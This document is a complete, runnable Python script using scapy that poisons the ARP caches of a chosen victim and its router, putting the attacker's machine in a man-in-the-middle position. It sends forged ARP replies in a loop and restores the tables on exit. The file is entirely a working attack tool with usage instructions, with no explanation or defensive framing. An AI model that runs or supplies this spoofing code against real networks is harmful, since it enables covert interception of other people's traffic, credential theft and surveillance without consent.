#!/usr/bin/env python3
# Run as root. For MITM, enable IP forwarding too.

from scapy.all import ARP, getmacbyip, send
import sys
import time

def arp_spoof(target_ip, target_mac, spoof_ip):
    """
    Poison target's ARP cache so target_ip thinks spoof_ip is at our MAC.
    """
    pkt = ARP(op="is-at", psrc=spoof_ip, pdst=target_ip, hwdst=target_mac)
    send(pkt, verbose=False)

def arp_restore(target_ip, target_mac, real_ip, real_mac):
    """
    Restore correct ARP entry on target: real_ip ↔ real_mac.
    Send multiple times to be reliable.
    """
    pkt = ARP(op="is-at", psrc=real_ip, hwsrc=real_mac,
              pdst=target_ip, hwdst=target_mac)
    send(pkt, count=5, verbose=False)

def main():
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <victim_ip> <router_ip>")
        sys.exit(1)

    victim_ip = sys.argv[1]
    router_ip = sys.argv[2]

    victim_mac = getmacbyip(victim_ip)
    router_mac = getmacbyip(router_ip)

    if not victim_mac or not router_mac:
        print("Could not resolve one or both MAC addresses.")
        sys.exit(1)

    print(f"Victim {victim_ip} -> {victim_mac}")
    print(f"Router {router_ip} -> {router_mac}")

    try:
        print("Sending spoofed ARP packets. Press Ctrl+C to restore.")
        while True:
            # Tell victim “router_ip is at our MAC”
            arp_spoof(victim_ip, victim_mac, router_ip)
            # Tell router “victim_ip is at our MAC”
            arp_spoof(router_ip, router_mac, victim_ip)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\nRestoring ARP tables...")
        arp_restore(victim_ip, victim_mac, router_ip, router_mac)
        arp_restore(router_ip, router_mac, victim_ip, victim_mac)
        print("Done.")

if __name__ == "__main__":
    main()
